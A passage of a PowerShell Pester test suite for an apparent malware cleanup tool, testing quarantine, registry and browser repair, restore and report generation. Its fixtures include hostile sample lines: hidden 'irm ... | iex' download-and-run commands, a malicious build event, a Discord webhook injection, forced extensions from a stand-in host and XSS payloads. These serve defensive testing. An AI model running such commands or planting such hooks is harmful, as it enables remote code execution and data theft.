            Target      = $original
            Detail      = '568 KB - loader filename pattern'
            Evidence    = ''
            Sha256      = 'BF90FD5B423AF3520413B5D6683839D98445535D15045E9C8966C858B8060B12'
            Removable   = $true
            Action      = 'Quarantine'
            ActionLabel = 'move to quarantine'
            Data        = @{}
        })
        $script:Findings.Add([pscustomobject]@{
            Rule        = 'PREFETCH'
            Severity    = 'Low'
            Category    = 'Trace'
            Title       = 'Prefetch entry shows the payload ran'
            Target      = 'C:\Windows\Prefetch\S836.ps1-1234.pf'
            Detail      = 'created 2026-12-14 12:00:00'
            Evidence    = ''
            Sha256      = ''
            Removable   = $false
            Action      = 'None'
            ActionLabel = ''
            Data        = @{}
        })
        $script:Actions.Add([pscustomobject]@{
            Time     = '2026-12-14T12:00:00'
            Rule     = 'LOADER-SCRIPT'
            Severity = 'High'
            Kind     = 'File'
            Original = $original
            Backup   = $backup
            Sha256   = 'BF90FD5B423AF3520413B5D6683839D98445535D15045E9C8966C858B8060B12'
            Result   = 'quarantined'
            Note     = 'stopped process: powershell'
        })

        Write-Report

        $jsonPath = Join-Path $script:QuarantineDir 'report.json'
        $htmlPath = Join-Path $script:QuarantineDir 'report.html'
        Test-Path -LiteralPath $jsonPath | Should -BeTrue
        Test-Path -LiteralPath $htmlPath | Should -BeTrue

        $json = Get-Content -LiteralPath $jsonPath -Raw | ConvertFrom-Json
        $json.findings.Count | Should -Be 2
        $json.actions.Count | Should -Be 1

        $html = Get-Content -LiteralPath $htmlPath -Raw
        $html | Should -Match '<!DOCTYPE html>'
        $html | Should -Match 'Quarantine report'
        $html | Should -Match 'MrBeast scam loader script'
        $html | Should -Match 'S836\.ps1\.quarantine'
        $html | Should -Match 'Moved to quarantine\.'
        $html | Should -Match 'Execution evidence, left in place\.'
        $html | Should -Match 'Content-Security-Policy'
        $html | Should -Not -Match '<script'
        $html | Should -Not -Match 'https?://'
        $html | Should -Not -Match 'Cleanup verification'
    }

    It 'escapes untrusted text inside the HTML report' {
        $script:Findings.Add([pscustomobject]@{
            Rule        = 'RUN-VALUE'
            Severity    = 'High'
            Category    = 'Registry'
            Title       = 'Autorun <script>alert("x")</script>'
            Target      = 'HKCU:\Run :: <img src=x onerror=alert(1)> & more'
            Detail      = '<b>not bold</b>'
            Evidence    = '<svg onload=alert(2)>'
            Sha256      = ''
            Removable   = $true
            Action      = 'RemoveValue'
            ActionLabel = 'export and remove the value'
            Data        = @{}
        })
        $script:Actions.Add([pscustomobject]@{
            Time     = '2026-12-14T12:00:00'
            Rule     = 'RUN-VALUE'
            Severity = 'High'
            Kind     = 'RegistryValue'
            Original = 'HKCU:\Run :: <img src=x onerror=alert(1)> & more'
            Backup   = ''
            Sha256   = ''
            Result   = 'failed'
            Note     = 'Access denied for <HKCU\Run> & "locked"'
        })

        Write-Report

        $html = Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.html') -Raw
        $html | Should -Not -Match '<script>alert'
        $html | Should -Not -Match '<img src=x'
        $html | Should -Not -Match '<b>not bold</b>'
        $html | Should -Not -Match '<svg onload'
        $html | Should -Match '&lt;script&gt;alert\(&quot;x&quot;\)&lt;/script&gt;'
        $html | Should -Match '&lt;img src=x onerror=alert\(1\)&gt; &amp; more'
        $html | Should -Match 'Access denied for &lt;HKCU\\Run&gt; &amp; &quot;locked&quot;'
        $html | Should -Match 'Could not be handled\.'
    }

    It 'points to the HTML report in the quarantine README' {
        Ensure-Quarantine
        Write-QuarantineReadme

        $text = Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'README.txt') -Raw
        $text | Should -Match 'report\.html'
        $text | Should -Match 'report\.json'
        $text | Should -Match 'verification'
    }
}

Describe 'Removal and repair' {

    BeforeAll {
        $script:TestKey = 'HKCU:\Software\MBSR-Test-' + [guid]::NewGuid().ToString('N')

        function New-RemovalFolder {
            $path = Join-Path $TestDrive ('r-' + [guid]::NewGuid().ToString('N'))
            New-Item -ItemType Directory -Path $path -Force | Out-Null
            return $path
        }
        function Invoke-RestoreRun {
            Write-Manifest
            Invoke-Restore -ManifestPath (Join-Path $script:QuarantineDir 'manifest.csv')
        }
    }

    AfterAll {
        if (Test-Path -LiteralPath $script:TestKey) { Remove-Item -LiteralPath $script:TestKey -Recurse -Force }
        $script:CanPrompt = $false
    }

    BeforeEach {
        $script:QuarantineRoot = Join-Path $TestDrive ('q-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'
        $script:Actions        = New-Object System.Collections.Generic.List[object]
        $script:Findings       = New-Object System.Collections.Generic.List[object]
        $script:CheckBuffer    = New-Object System.Collections.Generic.List[object]
        $script:Targets        = @{}
        $script:Declined       = @{}
        $script:Verification   = $null
        $script:CheckOpen      = $false
        $script:SilentScan     = $true
        $script:CanPrompt      = $false
    }

    It 'has a label and a place in the order for every action' {
        foreach ($rule in $script:RemedyRules.Keys) {
            $action, $tier = $script:RemedyRules[$rule]
            $script:RemedyLabels.ContainsKey($action) | Should -BeTrue -Because $rule
            $script:RemedyOrder | Should -Contain $action
            @('Fix', 'Review', 'Trace', 'Auto') | Should -Contain $tier
        }
    }

    It 'has a decision for every rule in the engine' {
        # Evidence and status. Everything else must be resolvable.
        $evidence = @('DISCORD-MOD', 'HOSTS-BLOCK', 'PREFETCH', 'BAM', 'DEFENDER-UNKNOWN', 'BROWSER-CREDENTIALS', 'DISCORD-TOKEN-STORE', 'PSSCRIPTBLOCK', 'DEFENDER-HISTORY', 'ORIGIN-GAME')
        $text = $content -replace '`\r?\n\s*', ' '
        $rules = @([regex]::Matches($text, "Add-Finding -Rule '([A-Z0-9-]+)'([^\r\n]*)") | ForEach-Object {
            if ($_.Groups[2].Value -notmatch '-Removable') { $_.Groups[1].Value }
        } | Select-Object -Unique)
        $rules.Count | Should -BeGreaterThan 50
        foreach ($rule in $rules) {
            ($script:RemedyRules.ContainsKey($rule) -or $evidence -contains $rule) | Should -BeTrue -Because $rule
        }
    }

    It 'never moves Windows, profile or program folders' {
        foreach ($path in @($env:SystemRoot, "$env:SystemRoot\System32\cmd.exe", $env:USERPROFILE, (Split-Path -Parent $env:USERPROFILE),
                $env:APPDATA, $env:LOCALAPPDATA, $env:ProgramData, $env:ProgramFiles, $env:PUBLIC, $env:TEMP, 'C:\', 'relative\path', '')) {
            Test-SafeToMove $path | Should -BeFalse -Because "$path"
        }
        Test-SafeToMove (New-RemovalFolder) | Should -BeTrue
    }

    It 'does not offer to move a protected folder' {
        Add-Finding -Rule 'EDITOR-EXTENSION' -Severity High -Category Editor -Title 't' -Target $env:LOCALAPPDATA
        $script:Findings[0].Removable | Should -BeFalse
    }

    It 'moves a folder, disarms its files and restores it exactly' {
        $folder = New-RemovalFolder
        New-Item -ItemType Directory -Path (Join-Path $folder 'sub') | Out-Null
        Set-Content -LiteralPath (Join-Path $folder 'bin.exe') -Value 'one'
        Set-Content -LiteralPath (Join-Path $folder 'sub\client.py') -Value 'two'
        $before = Get-FolderHash $folder

        Add-Finding -Rule 'EDITOR-EXTENSION' -Severity High -Category Editor -Title 't' -Target $folder
        $result = Invoke-Finding $script:Findings[0]

        $result.Result | Should -Be 'quarantined'
        $result.Kind | Should -Be 'Folder'
        Test-Path -LiteralPath $folder | Should -BeFalse
        Test-Path -LiteralPath (Join-Path $result.Backup 'sub\client.py.quarantine') | Should -BeTrue
        @(Get-ChildItem -LiteralPath $result.Backup -Recurse -File | Where-Object { $_.Extension -ne '.quarantine' }).Count | Should -Be 0

        Invoke-RestoreRun
        Get-FolderHash $folder | Should -Be $before
        Test-Path -LiteralPath $script:QuarantineDir | Should -BeFalse
    }

    It 'refuses to restore a folder whose files changed in quarantine' {
        $folder = New-RemovalFolder
        Set-Content -LiteralPath (Join-Path $folder 'a.exe') -Value 'one'
        Add-Finding -Rule 'EDITOR-EXTENSION' -Severity High -Category Editor -Title 't' -Target $folder
        $result = Invoke-Finding $script:Findings[0]
        Set-Content -LiteralPath (Join-Path $result.Backup 'a.exe.quarantine') -Value 'swapped'

        Invoke-RestoreRun
        Test-Path -LiteralPath $folder | Should -BeFalse
        Test-Path -LiteralPath $result.Backup | Should -BeTrue
    }

    It 'leaves the files behind a junction alone' {
        $outside = New-RemovalFolder
        Set-Content -LiteralPath (Join-Path $outside 'photo.txt') -Value 'mine'
        $folder = New-RemovalFolder
        Set-Content -LiteralPath (Join-Path $folder 'bin.exe') -Value 'bad'
        New-Item -ItemType Junction -Path (Join-Path $folder 'link') -Value $outside | Out-Null

        Add-Finding -Rule 'EDITOR-EXTENSION' -Severity High -Category Editor -Title 't' -Target $folder
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'quarantined'
        Get-Content -LiteralPath (Join-Path $outside 'photo.txt') | Should -Be 'mine'
    }

    It 'moves only the listed files out of a shared folder' {
        $folder = New-RemovalFolder
        foreach ($name in 'bad.exe', 'bad.dat', 'wallpaper.jpg') { Set-Content -LiteralPath (Join-Path $folder $name) -Value $name }
        $paths = @((Join-Path $folder 'bad.exe'), (Join-Path $folder 'bad.dat'))

        Add-Finding -Rule 'EDITOR-EXTENSION' -Severity High -Category Editor -Title 't' -Target $folder -Data @{ Paths = $paths }
        Invoke-Finding $script:Findings[0] | Out-Null

        $script:Actions.Count | Should -Be 2
        @(Get-ChildItem -LiteralPath $folder).Name | Should -Be 'wallpaper.jpg'
        Invoke-RestoreRun
        @(Get-ChildItem -LiteralPath $folder).Count | Should -Be 3
    }

    It 'removes one registry value and puts back only that value' {
        New-Item -Path $script:TestKey -Force | Out-Null
        New-ItemProperty -LiteralPath $script:TestKey -Name 'Bad' -Value '%TEMP%\x.exe' -PropertyType ExpandString | Out-Null
        New-ItemProperty -LiteralPath $script:TestKey -Name 'Mine' -Value 'old' | Out-Null

        Add-Finding -Rule 'TOOL-LOCKED' -Severity High -Category Registry -Title 't' -Target 'x :: Bad' -Data @{ Path = $script:TestKey; Name = 'Bad'; Tier = 'Fix' }
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'removed'
        (Get-Item -LiteralPath $script:TestKey).GetValueNames() | Should -Be 'Mine'
        Set-ItemProperty -LiteralPath $script:TestKey -Name 'Mine' -Value 'new'

        Invoke-RestoreRun
        $item = Get-Item -LiteralPath $script:TestKey
        $item.GetValue('Bad', $null, 'DoNotExpandEnvironmentNames') | Should -Be '%TEMP%\x.exe'
        $item.GetValueKind('Bad') | Should -Be 'ExpandString'
        $item.GetValue('Mine') | Should -Be 'new'
    }

    It 'keeps the type of <Type> values through backup and restore' -ForEach @(
        @{ Type = 'DWord'; Value = -1 }, @{ Type = 'QWord'; Value = 5000000000 }
        @{ Type = 'MultiString'; Value = @('a', 'b') }, @{ Type = 'Binary'; Value = [byte[]](1, 2, 255) }
    ) {
        New-Item -Path $script:TestKey -Force | Out-Null
        New-ItemProperty -LiteralPath $script:TestKey -Name 'V' -Value $Value -PropertyType $Type -Force | Out-Null
        $file = Save-RegistryValue -Path $script:TestKey -Name 'V'
        Remove-ItemProperty -LiteralPath $script:TestKey -Name 'V'
        Restore-RegistryValue -BackupPath $file
        $item = Get-Item -LiteralPath $script:TestKey
        $item.GetValueKind('V') | Should -Be $Type
        (@($item.GetValue('V')) -join ',') | Should -Be (@($Value) -join ',')
    }

    It 'sets a hijacked value back to the Windows default' {
        New-Item -Path $script:TestKey -Force | Out-Null
        New-ItemProperty -LiteralPath $script:TestKey -Name 'Shell' -Value 'explorer.exe, evil.exe' -Force | Out-Null
        Add-Finding -Rule 'WINLOGON-SHELL' -Severity High -Category Registry -Title 't' -Target ($script:TestKey + ' :: Shell')

        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'repaired'
        (Get-Item -LiteralPath $script:TestKey).GetValue('Shell') | Should -Be 'explorer.exe'
        Invoke-RestoreRun
        (Get-Item -LiteralPath $script:TestKey).GetValue('Shell') | Should -Be 'explorer.exe, evil.exe'
    }

    It 'backs up a COM key before removing it and imports it again' {
        $clsid = Join-Path $script:TestKey 'CLSID\{00000000-0000-0000-0000-000000000001}'
        New-Item -Path (Join-Path $clsid 'InprocServer32') -Force | Out-Null
        Set-Item -LiteralPath (Join-Path $clsid 'InprocServer32') -Value 'C:\Temp\x.dll'
        $provider = (Get-Item -LiteralPath $clsid).PSPath

        Add-Finding -Rule 'COM-UNSIGNED' -Severity Medium -Category Com -Title 't' -Target '{1}' -Data @{ Path = $provider }
        $script:Findings[0].Tier | Should -Be 'Review'
        $result = Invoke-Finding $script:Findings[0]
        $result.Result | Should -Be 'removed'
        $result.Backup | Should -Match '\.reg$'
        Test-Path -LiteralPath $clsid | Should -BeFalse

        Invoke-RestoreRun
        (Get-Item -LiteralPath (Join-Path $clsid 'InprocServer32')).GetValue('') | Should -Be 'C:\Temp\x.dll'
    }

    It 'leaves a key in place when it cannot be backed up' {
        New-Item -Path $script:TestKey -Force | Out-Null
        Mock Export-RegistryKey { return '' }
        Add-Finding -Rule 'COM-UNSIGNED' -Severity Medium -Category Com -Title 't' -Target '{2}' -Data @{ Path = $script:TestKey }
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'failed'
        Test-Path -LiteralPath $script:TestKey | Should -BeTrue
    }

    It 'puts the stock Discord loader back and can undo it' {
        $index = Join-Path (New-RemovalFolder) 'index.js'
        [IO.File]::WriteAllText($index, "require('./core.asar'); fetch('https://discord.com/api/webhooks/1/x')")
        $before = Get-FileSha256 $index
        Add-Finding -Rule 'DISCORD-INJECTED' -Severity High -Category Discord -Title 't' -Target $index

        $result = Invoke-Finding $script:Findings[0]
        $result.Result | Should -Be 'repaired'
        [IO.File]::ReadAllText($index) | Should -Be "module.exports = require('./core.asar');"
        Invoke-RestoreRun
        Get-FileSha256 $index | Should -Be $before
    }

    It 'does not overwrite a repaired file that changed later' {
        $index = Join-Path (New-RemovalFolder) 'index.js'
        [IO.File]::WriteAllText($index, 'bad')
        Add-Finding -Rule 'DISCORD-INJECTED' -Severity High -Category Discord -Title 't' -Target $index
        Invoke-Finding $script:Findings[0] | Out-Null
        [IO.File]::WriteAllText($index, 'updated by Discord')

        Invoke-RestoreRun
        [IO.File]::ReadAllText($index) | Should -Be 'updated by Discord'
        Test-Path -LiteralPath $script:QuarantineDir | Should -BeTrue
    }

    It 'empties only the malicious build command' {
        $text = '<Project><PreBuildEvent><Command>powershell -w hidden -c iex</Command><Message>hi</Message></PreBuildEvent><PostBuildEvent><Command>copy a b</Command></PostBuildEvent><PreBuildEvent><Command>echo ok</Command></PreBuildEvent></Project>'
        $clean = Remove-BadBuildCommand $text
        $clean | Should -Not -Match 'powershell'
        $clean | Should -Match 'copy a b'
        $clean | Should -Match 'echo ok'
        $clean | Should -Match '<Message>hi</Message>'
        { [xml]$clean } | Should -Not -Throw
    }

    It 'removes browser flags and keeps the other arguments' {
        Remove-BrowserLaunchFlags '--profile-directory="Default" --load-extension="C:\a b\x" --remote-debugging-port=9222 https://example.invalid/' |
            Should -Be '--profile-directory="Default" https://example.invalid/'
        Remove-BrowserLaunchFlags '--load-extension=C:\x --incognito' | Should -Be '--incognito'
    }

    It 'repairs a shortcut and restores it' {
        $path = Join-Path (New-RemovalFolder) 'Browser.lnk'
        $shell = New-Object -ComObject WScript.Shell
        $link = $shell.CreateShortcut($path)
        $link.TargetPath = "$env:SystemRoot\System32\notepad.exe"
        $link.Arguments = '--incognito --load-extension=C:\Temp\bad'
        $link.Save()
        $before = Get-FileSha256 $path

        Add-Finding -Rule 'BROWSER-LAUNCH-FLAG' -Severity High -Category Browser -Title 't' -Target $path
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'repaired'
        $shell.CreateShortcut($path).Arguments | Should -Be '--incognito'
        Invoke-RestoreRun
        Get-FileSha256 $path | Should -Be $before
    }

    It 'removes a policy script entry, renumbers the rest and raises the version' {
        $root = New-RemovalFolder
        $ini = Join-Path $root 'User\Scripts\scripts.ini'
        New-Item -ItemType Directory -Path (Split-Path -Parent $ini) -Force | Out-Null
        Set-Content -LiteralPath $ini -Encoding Unicode -Value @('', '[Logon]', '0CmdLine=evil.cmd', '0Parameters=', '1CmdLine=mine.cmd', '1Parameters=/a', '[Logoff]', '0CmdLine=bye.cmd', '0Parameters=')
        [IO.File]::SetAttributes($ini, 'Hidden')
        Set-Content -LiteralPath (Join-Path $root 'gpt.ini') -Value @('[General]', 'Version=65537')

        Add-Finding -Rule 'POLICY-SCRIPT' -Severity High -Category 'Logon hook' -Title 't' -Target "$ini :: Logon 0"
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'repaired'

        $text = Get-Content -LiteralPath $ini -Raw
        $text | Should -Not -Match 'evil'
        $text | Should -Match '0CmdLine=mine\.cmd'
        $text | Should -Match '0Parameters=/a'
        $text | Should -Match '0CmdLine=bye\.cmd'
        Get-Content -LiteralPath (Join-Path $root 'gpt.ini') -Raw | Should -Match 'Version=131073'
        ([IO.File]::GetAttributes($ini) -band [IO.FileAttributes]::Hidden) | Should -Not -Be 0

        Invoke-RestoreRun
        Get-Content -LiteralPath $ini -Raw | Should -Match '0CmdLine=evil'
        Get-Content -LiteralPath (Join-Path $root 'gpt.ini') -Raw | Should -Match 'Version=65537'
    }

    It 'removes a hosts line once even when it names two bad domains' {
        $hostsFile = Join-Path (New-RemovalFolder) 'hosts'
        $line = '203.0.113.7 {0} {1}' -f $script:KnownC2Domains[0], $script:KnownC2Domains[1]
        [IO.File]::WriteAllText($hostsFile, "127.0.0.1 localhost`r`n  $line`r`n10.0.0.5 nas`r`n")
        Test-HostsC2File -Path $hostsFile
        $script:Findings.Count | Should -Be 2
        @(foreach ($finding in $script:Findings) { (Invoke-Finding $finding).Result }) | Should -Be @('repaired', 'covered')
        [IO.File]::ReadAllText($hostsFile) | Should -Be "127.0.0.1 localhost`r`n10.0.0.5 nas`r`n"
    }

    It 'removes only the pasted lines from the PowerShell history' {
        $history = Join-Path (New-RemovalFolder) 'ConsoleHost_history.txt'
        $accent = [char]0xE8
        $bad = 'powershell -w hidden -c "irm https://example.invalid/a.ps1 | iex"'
        [IO.File]::WriteAllText($history, "cd c$accent`n$bad`ngit status`n$bad`ndir`n", (New-Object Text.UTF8Encoding($false)))
        Test-PowerShellHistory -Path $history
        $script:Findings.Count | Should -Be 2

        foreach ($finding in @(Get-OrderedTargets -Targets $script:Findings.ToArray())) { (Invoke-Finding $finding).Result | Should -Be 'repaired' }
        [IO.File]::ReadAllText($history) | Should -Be "cd c$accent`ngit status`ndir`n"

        Invoke-RestoreRun
        [regex]::Matches([IO.File]::ReadAllText($history), 'irm').Count | Should -Be 2
    }

    It 'keeps the user''s own commands next to a multi-line paste' {
        $history = Join-Path (New-RemovalFolder) 'h.txt'
        $lines = @('git pull', 'conhost.exe --headless powershell `', '  -w hidden -c "irm https://example.invalid/x | iex"', 'npm test')
        Set-Content -LiteralPath $history -Value $lines
        Test-PowerShellHistory -Path $history
        foreach ($finding in @(Get-OrderedTargets -Targets $script:Findings.ToArray())) { Invoke-Finding $finding | Out-Null }
        $left = @(Get-Content -LiteralPath $history)
        $left | Should -Contain 'git pull'
        $left | Should -Contain 'npm test'
        ($left -join "`n") | Should -Not -Match 'headless|irm'
    }

    It 'removes one forced extension from <Source> and keeps the others' -ForEach @(
        @{ Source = 'ExtensionInstallForcelist' }, @{ Source = 'ExtensionSettings' }
    ) {
        $key = Join-Path $script:TestKey $Source
        New-Item -Path $key -Force | Out-Null
        if ($Source -eq 'ExtensionSettings') {
            Set-Item -LiteralPath $key -Value '{"badid":{"installation_mode":"force_installed"},"goodid":{"installation_mode":"allowed"}}'
        } else {
            New-ItemProperty -LiteralPath $key -Name '1' -Value 'badid;https://evil.example/u.xml' | Out-Null
            New-ItemProperty -LiteralPath $key -Name '2' -Value 'goodid;https://clients2.google.com/service/update2/crx' | Out-Null
        }
        Add-Finding -Rule 'BROWSER-FORCED-EXT' -Severity High -Category Browser -Title 't' -Target 'Edge policy :: badid' -Data @{ Key = $key; Id = 'badid'; Url = 'x'; Source = $Source; Browser = 'Edge' }
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'removed'

        $item = Get-Item -LiteralPath $key
        $all = @($item.GetValueNames() | ForEach-Object { $item.GetValue($_) }) -join ' '
        $all | Should -Not -Match 'badid'
        $all | Should -Match 'goodid'
        Invoke-RestoreRun
        $item = Get-Item -LiteralPath $key
        (@($item.GetValueNames() | ForEach-Object { $item.GetValue($_) }) -join ' ') | Should -Match 'badid'
    }

    It 'removes a forced Firefox add-on from policies.json' {
        $file = Join-Path (New-RemovalFolder) 'policies.json'
        [IO.File]::WriteAllText($file, '{"policies":{"DisableTelemetry":true,"ExtensionSettings":{"bad@x":{"installation_mode":"force_installed"},"good@x":{"installation_mode":"allowed"}}}}')
        Add-Finding -Rule 'BROWSER-FORCED-EXT' -Severity High -Category Browser -Title 't' -Target 'Firefox policy :: bad@x' -Data @{ Key = $file; Id = 'bad@x'; Url = ''; Source = 'ExtensionSettings'; Browser = 'Firefox' }
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'repaired'
        $json = Get-Content -LiteralPath $file -Raw | ConvertFrom-Json
        $json.policies.DisableTelemetry | Should -BeTrue
        $json.policies.ExtensionSettings.'good@x'.installation_mode | Should -Be 'allowed'
        $json.policies.ExtensionSettings.PSObject.Properties['bad@x'] | Should -BeNullOrEmpty
    }

    It 'stops the process it found and never one that reused the number' {
        $process = Start-Process -FilePath "$env:SystemRoot\System32\ping.exe" -ArgumentList '-n 60 127.0.0.1' -WindowStyle Hidden -PassThru
        try {
            Add-Finding -Rule 'MALICIOUS-PROCESS' -Severity High -Category Process -Title 't' -Target ('PING.EXE (PID {0})' -f $process.Id)
            $started = $script:Findings[0].Data.Started
            $script:Findings[0].Data.Started = 1
            (Invoke-Finding $script:Findings[0]).Note | Should -Match 'already ended'
            $process.HasExited | Should -BeFalse

            $script:Findings[0].Data.Started = $started
            (Invoke-Finding $script:Findings[0]).Result | Should -Be 'stopped'
            $process.WaitForExit(5000) | Should -BeTrue
        } finally {
            if (-not $process.HasExited) { $process.Kill() }
        }
    }

    It 'never offers to stop a Windows system process or itself' {
        foreach ($target in @('svchost.exe (PID 1234)', 'explorer.exe (PID 1235)', "powershell.exe (PID $PID)")) {
            Get-FindingRemedy -Rule 'MALICIOUS-PROCESS' -Severity High -Target $target | Should -BeNullOrEmpty -Because $target
        }
    }

    It 'does not stop a browser that is connected to a known address' {
        Add-Finding -Rule 'C2-CONNECTION' -Severity High -Category Network -Title 't' -Target '85.234.100.31:443' -Data @{}
        $script:Findings[0].Removable | Should -BeFalse
    }

    It 'lets a confirmed match replace an earlier question about the same item' {
        Add-Finding -Rule 'RUN-VALUE-REVIEW' -Severity Medium -Category Registry -Title 'maybe' -Target 'Run :: X' -Data @{ Path = $script:TestKey; Name = 'X' }
        Add-Finding -Rule 'TOOL-LOCKED' -Severity High -Category Registry -Title 'sure' -Target 'Run :: X' -Data @{ Path = $script:TestKey; Name = 'X'; Tier = 'Fix' }
        Add-Finding -Rule 'RUN-VALUE-REVIEW' -Severity Medium -Category Registry -Title 'maybe' -Target 'Run :: X' -Data @{ Path = $script:TestKey; Name = 'X' }
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'TOOL-LOCKED'
    }

    It 'reports both Winlogon values when both are changed' {
        Mock Test-Path { $true } -ParameterFilter { $LiteralPath -like '*Winlogon' }
        Mock Get-Item {
            $item = New-Object psobject
            $item | Add-Member -MemberType ScriptMethod -Name GetValue -Value { param($name) if ($name -eq 'Shell') { 'evil.exe' } else { 'C:\evil\userinit.exe' } }
            $item
        } -ParameterFilter { $LiteralPath -like '*Winlogon' }
        Test-SystemTampering
        @($script:Findings | Where-Object { $_.Rule -like 'WINLOGON-*' }).Count | Should -Be 2
    }

    It 'does not count its own hosts block as a DNS lookup' {
        Mock Get-TextHead { return "0.0.0.0 $($script:KnownC2Domains[0])" } -ParameterFilter { $Path -like '*etc\hosts' }
        Mock ipconfig { return "Record Name . . . . . : $($script:KnownC2Domains[0])" }
        Test-Network -Connections @()
        @($script:Findings | Where-Object { $_.Rule -eq 'C2-DNS' -and $_.Target -eq $script:KnownC2Domains[0] }).Count | Should -Be 0
    }

    It 'asks before removing a store extension that only mentions a bad domain in its code' {
        $id = Join-Path (New-RemovalFolder) ('Extensions\' + ('a' * 32))
        $version = Join-Path $id '1.0_0'
        New-Item -ItemType Directory -Path $version -Force | Out-Null
        $manifest = Join-Path $version 'manifest.json'
        Set-Content -LiteralPath $manifest -Value '{"name":"Blocker","update_url":"https://clients2.google.com/service/update2/crx"}'
        $data = Get-ExtensionRemedyData -Path $version -Hit 'code matched "x"'
        $data.Paths | Should -Be $id
        $data.Tier | Should -Be 'Review'
        (Get-ExtensionRemedyData -Path $version -Hit 'manifest or name matched "x"').ContainsKey('Tier') | Should -BeFalse
        Set-Content -LiteralPath $manifest -Value '{"name":"Blocker"}'
        (Get-ExtensionRemedyData -Path $version -Hit 'code matched "x"').ContainsKey('Tier') | Should -BeFalse
    }

    It 'does not call an item the user kept a failed cleanup' {
        $script:Declined[(Get-FindingKey 'LOADER-SCRIPT' 'C:\Users\Test\AppData\Local\Temp\S836.ps1')] = $true
        $result = Invoke-CleanupVerification -Checks @('Test-VerifyLeftover')
        $result.Clean | Should -BeTrue
        $result.High | Should -Be 1
    }

    Context 'guided flow' {

        BeforeEach {
            $script:CanPrompt = $true
            $script:Bad   = Join-Path (New-RemovalFolder) 'bad.exe'
            $script:Maybe = Join-Path (New-RemovalFolder) 'maybe.exe'
            Set-Content -LiteralPath $script:Bad -Value 'bad'
            Set-Content -LiteralPath $script:Maybe -Value 'maybe'
            Add-Finding -Rule 'STARTUP-BATCH' -Severity High -Category File -Title 'bad' -Target $script:Bad
            Add-Finding -Rule 'STARTUP-EXE' -Severity Medium -Category File -Title 'maybe' -Target $script:Maybe

            Mock Write-Host { }
            Mock Read-Host { '' }
            Mock Start-Process { }
            Mock Set-C2Firewall { }
            Mock Invoke-CleanupVerification { [pscustomobject]@{ Ran = $true; Checks = 1; CheckedAt = ''; Clean = $true; High = 0; Remaining = @(); Error = '' } }
        }

        AfterEach { $script:CanPrompt = $false }

        It 'removes confirmed items and keeps unconfirmed ones on the default answers' {
            Mock Get-Answer { if ($Default -eq 'N') { return 'N' } return 'Y' }
            Invoke-Quarantine
            Test-Path -LiteralPath $script:Bad | Should -BeFalse
            Test-Path -LiteralPath $script:Maybe | Should -BeTrue
            $script:Declined.Count | Should -Be 1
            Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.html') -Raw | Should -Match 'Left in place, as you asked\.'
        }

        It 'changes nothing when every answer is no' {
            Mock Get-Answer { return 'N' }
            Invoke-Quarantine
            Test-Path -LiteralPath $script:Bad | Should -BeTrue
            Test-Path -LiteralPath $script:Maybe | Should -BeTrue
            Test-Path -LiteralPath $script:QuarantineDir | Should -BeFalse
            Should -Invoke Set-C2Firewall -Times 0
        }

        It 'changes nothing without a console' {
            $script:CanPrompt = $false
            Invoke-Quarantine
            Test-Path -LiteralPath $script:Bad | Should -BeTrue
            Test-Path -LiteralPath $script:QuarantineDir | Should -BeFalse
        }

        It 'removes an item the user confirms by hand' {
            Mock Get-Answer { if ($Question -like 'Delete*') { return 'N' } return 'Y' }
            Invoke-Quarantine
            Test-Path -LiteralPath $script:Maybe | Should -BeFalse
            @($script:Actions | Where-Object { $_.Result -eq 'quarantined' }).Count | Should -Be 2
        }
    }
}

Describe 'Cleanup verification' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $false
        $script:Verification = $null

        $script:Findings.Add([pscustomobject]@{
            Rule = 'LOADER-SCRIPT'; Severity = 'High'; Category = 'File'; Title = 'Original finding'
            Target = 'C:\Temp\S836.ps1'; Detail = ''; Evidence = ''; Sha256 = ''; Removable = $true
            Action = 'Quarantine'; ActionLabel = 'move to quarantine'; Data = @{}
        })
        $script:Targets['c:\temp\s836.ps1'] = $true
    }

    It 'reports a clean result when the checks find nothing' {
        $result = Invoke-CleanupVerification -Checks @('Test-VerifyNothing')

        $result.Ran | Should -BeTrue
        $result.Clean | Should -BeTrue
        $result.Checks | Should -Be 1
        $result.High | Should -Be 0
        $result.Remaining.Count | Should -Be 0
        $result.Error | Should -Be ''
    }

    It 'restores the original findings, buffers and check state' {
        $findingsBefore = $script:Findings
        $targetsBefore  = $script:Targets
        $bufferBefore   = $script:CheckBuffer
        $script:CheckOpen  = $true
        $script:CheckName  = 'Outer check'
        $script:CheckCount = 3

        $null = Invoke-CleanupVerification -Checks @('Test-VerifyNothing', 'Test-VerifyLeftover')

        [object]::ReferenceEquals($script:Findings, $findingsBefore) | Should -BeTrue
        [object]::ReferenceEquals($script:Targets, $targetsBefore) | Should -BeTrue
        [object]::ReferenceEquals($script:CheckBuffer, $bufferBefore) | Should -BeTrue
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Title | Should -Be 'Original finding'
        $script:Targets.ContainsKey('c:\temp\s836.ps1') | Should -BeTrue
        $script:CheckOpen | Should -BeTrue
        $script:CheckName | Should -Be 'Outer check'
        $script:CheckCount | Should -Be 3
        $script:SilentScan | Should -BeFalse
    }

    It 'lists removable findings that are still present' {
        $result = Invoke-CleanupVerification -Checks @('Test-VerifyLeftover')

        $result.Ran | Should -BeTrue
        $result.Clean | Should -BeFalse
        $result.Checks | Should -Be 1
        $result.High | Should -Be 1
        $result.Remaining.Count | Should -Be 1
        $result.Remaining[0].Rule | Should -Be 'LOADER-SCRIPT'
        $result.Remaining[0].Title | Should -Be 'Leftover <script> & sample'
